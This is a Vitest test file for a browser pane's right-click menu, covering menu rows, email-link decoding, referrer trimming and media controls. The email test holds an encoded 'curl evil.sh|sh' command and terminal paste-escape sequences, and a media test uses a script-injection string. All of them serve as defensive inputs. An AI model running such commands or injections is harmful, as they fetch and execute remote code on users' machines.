import { describe, expect, it } from 'vitest';

import {
    downloadReferrer,
    emailAddress,
    mediaActionScript,
    pageMenuLogLine,
    pageMenuTargets,
    pageMenuTemplate,
    type PageMediaAction,
    type PageMenuActions,
    type PageMenuParams,
    type PageMenuState
} from './page-menu.js';

const LINK = 'https://example.com/a?b=1&c=2';
const IMAGE = 'https://example.com/cat.png';

const EDIT_FLAGS = { canUndo: true, canRedo: true, canCut: true, canCopy: true, canPaste: true, canSelectAll: true };
const MEDIA_FLAGS = {
    inError: false,
    isPaused: true,
    isMuted: false,
    hasAudio: true,
    isLooping: false,
    canLoop: true,
    isControlsVisible: false,
    canToggleControls: true
};

function params(overrides: Partial<PageMenuParams> = {}): PageMenuParams {
    return {
        linkURL: '',
        srcURL: '',
        mediaType: 'none',
        hasImageContents: false,
        isEditable: false,
        selectionText: '',
        formControlType: 'none',
        editFlags: EDIT_FLAGS,
        mediaFlags: MEDIA_FLAGS,
        ...overrides
    };
}

function state(overrides: Partial<PageMenuState> = {}): PageMenuState {
    return {
        platform: 'darwin',
        url: 'https://example.com/',
        canGoBack: true,
        canGoForward: false,
        canCopyImage: true,
        ...overrides
    };
}

function recorder(): { actions: PageMenuActions; calls: unknown[][] } {
    const calls: unknown[][] = [];
    const actions = new Proxy({} as PageMenuActions, {
        get: (_target, name) => (...args: unknown[]) => {
            calls.push([name, ...args]);
        }
    });
    return { actions, calls };
}

function build(over: Partial<PageMenuParams> = {}, live: Partial<PageMenuState> = {}) {
    const { actions, calls } = recorder();
    const template = pageMenuTemplate(params(over), state(live), actions);
    const find = (label: string) => {
        const row = template.find((item) => item.label === label);
        if (row === undefined) throw new Error(`no row "${label}"`);
        return row;
    };
    return {
        rows: template.map((item) => (item.type === 'separator' ? '---' : String(item.label ?? item.role))),
        enabled: (label: string) => find(label).enabled !== false,
        checked: (label: string) => find(label).checked,
        click: (label: string) => {
            (find(label).click as unknown as () => void)();
            return calls.at(-1);
        }
    };
}

describe('the rows follow what was clicked', () => {
    it('bare page', () => {
        const menu = build();
        expect(menu.rows).toEqual([
            'Back', 'Forward', 'Reload', '---',
            'Copy Page URL', 'Open Page in Browser', '---',
            'Select All', '---',
            'Inspect Element'
        ]);
        expect(menu.enabled('Back')).toBe(true);
        expect(menu.enabled('Forward')).toBe(false);
        expect(menu.click('Copy Page URL')).toEqual(['copyText', 'https://example.com/']);
        expect(menu.click('Select All')).toEqual(['edit', 'selectAll']);
    });

    it('a blank tab has no address to copy or open, and a local file is not for the browser', () => {
        const nav = ['Back', 'Forward', 'Reload', '---'];
        const rest = ['Select All', '---', 'Inspect Element'];
        expect(build({}, { url: '' }).rows).toEqual([...nav, ...rest]);
        expect(build({}, { url: 'about:blank' }).rows).toEqual([...nav, ...rest]);
        expect(build({}, { url: 'file:///tmp/a.html' }).rows).toEqual([...nav, 'Copy Page URL', '---', ...rest]);
    });

    it('a link', () => {
        const menu = build({ linkURL: LINK });
        expect(menu.rows).toEqual([
            'Open Link in New Tab', 'Open Link in Browser', 'Copy Link', '---', 'Inspect Element'
        ]);
        expect(menu.click('Open Link in New Tab')).toEqual(['openInNewTab', LINK]);
        expect(menu.click('Open Link in Browser')).toEqual(['openInBrowser', LINK]);
        expect(menu.click('Copy Link')).toEqual(['copyText', LINK]);
    });

    it('a link that is no web address can only be copied', () => {
        for (const linkURL of ['javascript:void(0)', 'tel:+611234', 'file:///etc/hosts']) {
            expect(build({ linkURL }).rows).toEqual(['Copy Link', '---', 'Inspect Element']);
        }
    });

    it('an email link gives the address alone', () => {
        const menu = build({ linkURL: 'mailto:a%2Bb@x.com?subject=hi' });
        expect(menu.rows).toEqual(['Copy Email Address', '---', 'Inspect Element']);
        expect(menu.click('Copy Email Address')).toEqual(['copyText', 'a+b@x.com']);
        expect(emailAddress('mailto:100%@x.com')).toBe('100%@x.com');
        // Decoded, these would run a command when pasted into a terminal, or end its paste early.
        for (const hidden of ['a%0Acurl%20evil.sh|sh%0A', 'a%0D@x.com', 'a%1B[201~@x.com', 'a%C2%9B@x.com']) {
            expect(emailAddress(`mailto:${hidden}`)).toBe(hidden);
        }
        // No address in it at all: it is still a link.
        expect(build({ linkURL: 'mailto:?subject=hi' }).rows).toContain('Copy Link');
    });

    it('a linked image gets both groups', () => {
        const menu = build({ linkURL: LINK, mediaType: 'image', srcURL: IMAGE, hasImageContents: true });
        expect(menu.rows).toEqual([
            'Open Link in New Tab', 'Open Link in Browser', 'Copy Link', '---',
            'Open Image in New Tab', 'Save Image As…', 'Copy Image', 'Copy Image Address', '---',
            'Inspect Element'
        ]);
        expect(menu.click('Save Image As…')).toEqual(['save', IMAGE]);
        expect(menu.click('Copy Image')).toEqual(['copyImage']);
    });

    it('greys what an image cannot do', () => {
        const image = { mediaType: 'image', srcURL: IMAGE, hasImageContents: true };
        // A cross-site iframe: `copyImageAt` would silently copy nothing.
        expect(build(image, { canCopyImage: false }).enabled('Copy Image')).toBe(false);
        expect(build(image, { canCopyImage: false }).enabled('Save Image As…')).toBe(true);
        const broken = build({ ...image, hasImageContents: false });
        expect(broken.enabled('Copy Image')).toBe(false);
        expect(broken.enabled('Save Image As…')).toBe(false);
    });

    it('an inline image has no tab to open in, and a canvas can only be copied', () => {
        const inline = build({ mediaType: 'image', srcURL: 'data:image/png;base64,AA', hasImageContents: true });
        expect(inline.rows).toEqual(['Save Image As…', 'Copy Image', 'Copy Image Address', '---', 'Inspect Element']);
        const canvas = build({ mediaType: 'canvas' });
        expect(canvas.rows).toEqual(['Copy Image', '---', 'Inspect Element']);
        expect(canvas.enabled('Copy Image')).toBe(true);
    });

    it('a video', () => {
        const menu = build({ mediaType: 'video', srcURL: 'https://example.com/v.mp4' });
        expect(menu.rows).toEqual([
            'Play', 'Mute', 'Loop', 'Show Controls', '---',
            'Open Video in New Tab', 'Copy Video Address', '---',
            'Inspect Element'
        ]);
        expect(menu.click('Play')).toEqual(['media', 'play']);
    });

    it('media rows read the state they toggle', () => {
        const menu = build({
            mediaType: 'audio',
            srcURL: 'blob:https://example.com/1',
            mediaFlags: { ...MEDIA_FLAGS, isPaused: false, isMuted: true, isLooping: true, canToggleControls: false }
        });
        // A `blob:` source has no address worth giving away.
        expect(menu.rows).toEqual(['Pause', 'Unmute', 'Loop', 'Show Controls', '---', 'Inspect Element']);
        expect(menu.checked('Loop')).toBe(true);
        expect(menu.enabled('Show Controls')).toBe(false);
        // Each row asks for what it says, so a player that changed under the open menu is not flipped.
        expect(menu.click('Pause')).toEqual(['media', 'pause']);
        expect(menu.click('Unmute')).toEqual(['media', 'unmute']);
        expect(menu.click('Loop')).toEqual(['media', 'loop-off']);
    });

    it('selected text', () => {
        const menu = build({ selectionText: 'some words' });
        expect(menu.rows).toEqual([
            'Copy', '---', 'Look Up “some words”', 'Speech', 'services', '---', 'Inspect Element'
        ]);
        expect(menu.click('Copy')).toEqual(['edit', 'copy']);
        expect(build({ selectionText: 'some words' }, { platform: 'linux' }).rows).toEqual([
            'Copy', '---', 'Inspect Element'
        ]);
        // macOS selects what is right-clicked, which between paragraphs is only whitespace.
        expect(build({ selectionText: ' \n' }).rows[0]).toBe('Back');
    });

    it('a text field, greyed the way the edit flags say', () => {
        const menu = build({ isEditable: true, editFlags: { ...EDIT_FLAGS, canUndo: false, canPaste: false } });
        expect(menu.rows).toEqual([
            'Undo', 'Redo', '---',
            'Cut', 'Copy', 'Paste', 'Paste and Match Style', 'Select All', '---',
            'Inspect Element'
        ]);
        expect(menu.enabled('Undo')).toBe(false);
        expect(menu.enabled('Redo')).toBe(true);
        expect(menu.enabled('Paste')).toBe(false);
        expect(menu.enabled('Paste and Match Style')).toBe(false);
        expect(menu.click('Paste and Match Style')).toEqual(['edit', 'pasteAndMatchStyle']);
    });

    it('never offers to look up or speak a password', () => {
        const field = { isEditable: true, selectionText: '••••••' };
        expect(build({ ...field, formControlType: 'input-password' }).rows).not.toContain('Speech');
        expect(build({ ...field, formControlType: 'input-text' }).rows).toContain('Speech');
    });
});

describe('the log line', () => {
    it('names the kinds of thing clicked and none of their content', () => {
        const clicked = params({ linkURL: LINK, mediaType: 'image', srcURL: IMAGE, selectionText: 'secret' });
        expect(pageMenuLogLine('P1', pageMenuTargets(clicked))).toBe(
            'web pane P1: right-click menu for link + image + selection'
        );
        expect(pageMenuTargets(params())).toEqual(['page']);
    });
});

describe('downloadReferrer', () => {
    const page = 'https://a.com/gallery?id=1#top';
    it('says no more than the page itself would have', () => {
        expect(downloadReferrer(page, 'https://a.com/x.png', 'strict-origin-when-cross-origin')).toBe('https://a.com/gallery?id=1');
        expect(downloadReferrer(page, 'https://cdn.com/x.png', 'strict-origin-when-cross-origin')).toBe('https://a.com/');
        expect(downloadReferrer(page, 'https://cdn.com/x.png', 'unsafe-url')).toBe('https://a.com/');
        expect(downloadReferrer(page, 'https://a.com/x.png', 'origin')).toBe('https://a.com/');
        expect(downloadReferrer('https://user:pw@a.com/p', 'https://a.com/x.png', 'default')).toBe('https://a.com/p');
    });
    it('is absent where the page would have sent none', () => {
        expect(downloadReferrer(page, 'https://a.com/x.png', 'no-referrer')).toBeNull();
        expect(downloadReferrer(page, 'https://cdn.com/x.png', 'same-origin')).toBeNull();
        expect(downloadReferrer(page, 'http://a.com/x.png', 'default')).toBeNull();
        expect(downloadReferrer('file:///tmp/a.html', 'https://a.com/x.png', 'default')).toBeNull();
        expect(downloadReferrer('about:srcdoc', 'https://a.com/x.png', 'default')).toBeNull();
        expect(downloadReferrer(page, 'data:image/png;base64,AA', 'default')).toBeNull();
    });
});

describe('mediaActionScript', () => {
    class FakeMedia {
        shadowRoot: unknown = null;
        muted = false;
        paused = true;
        pause(): void {
            this.paused = true;
        }
        play(): Promise<void> {
            this.paused = false;
            return Promise.resolve();
        }
        constructor(
            readonly currentSrc: string,
            readonly left: number
        ) {}
        getBoundingClientRect() {
            return { left: this.left, right: this.left + 100, top: 0, bottom: 100 };
        }
    }
    const root = (...nodes: unknown[]) => ({ querySelectorAll: () => nodes });
    const run = (
        document: unknown,
        src: string,
        point: { x: number; y: number } | null,
        action: PageMediaAction = 'mute'
    ): unknown =>
        new Function('document', 'HTMLMediaElement', `return ${mediaActionScript(action, src, point)}`)(
            document,
            FakeMedia
        );

    it('picks the element under the point among those with the same source', () => {
        const [first, second, other] = [new FakeMedia('a', 0), new FakeMedia('a', 200), new FakeMedia('b', 200)];
        expect(run(root(first, second, other), 'a', { x: 250, y: 50 })).toBe(true);
        expect([first, second, other].map((node) => node.muted)).toEqual([false, true, false]);
    });

    it('falls back to the source alone in a subframe, and looks inside open shadow roots', () => {
        const [plain, inner] = [new FakeMedia('a', 0), new FakeMedia('b', 0)];
        expect(run(root(plain, { shadowRoot: root(inner) }), 'b', null)).toBe(true);
        expect([plain.muted, inner.muted]).toEqual([false, true]);
    });

    it('does nothing when it cannot tell which player was clicked', () => {
        expect(run(root(), 'a', null)).toBe(false);
        // Two with the same source in a subframe, where there is no point to choose by.
        const twins = [new FakeMedia('a', 0), new FakeMedia('a', 200)];
        expect(run(root(...twins), 'a', null)).toBe(false);
        // The clicked one is out of reach (a closed shadow root); another player is not a stand-in.
        const other = new FakeMedia('b', 0);
        expect(run(root(other), 'a', { x: 50, y: 50 })).toBe(false);
        expect([...twins, other].map((node) => node.muted)).toEqual([false, false, false]);
    });

    it('still finds the only player with that source after the page scrolled', () => {
        const media = new FakeMedia('a', 500);
        expect(run(root(media), 'a', { x: 50, y: 50 })).toBe(true);
        expect(media.muted).toBe(true);
    });

    it('sets what was asked for rather than flipping it', () => {
        const media = new FakeMedia('a', 0);
        run(root(media), 'a', null, 'pause');
        expect(media.paused).toBe(true);
        run(root(media), 'a', null, 'play');
        run(root(media), 'a', null, 'play');
        expect(media.paused).toBe(false);
    });

    it('keeps what a page throws to itself: a rejection would carry the text to the shell log', () => {
        const media = new FakeMedia('a', 0);
        media.play = () => {
            throw new Error('https://secret.example/token');
        };
        expect(run(root(media), 'a', null, 'play')).toBe(false);
    });

    it('carries an address into the script as data', () => {
        const src = 'https://x/"); alert(1); ("';
        const media = new FakeMedia(src, 0);
        expect(run(root(media), src, null)).toBe(true);
        expect(media.muted).toBe(true);
    });
});
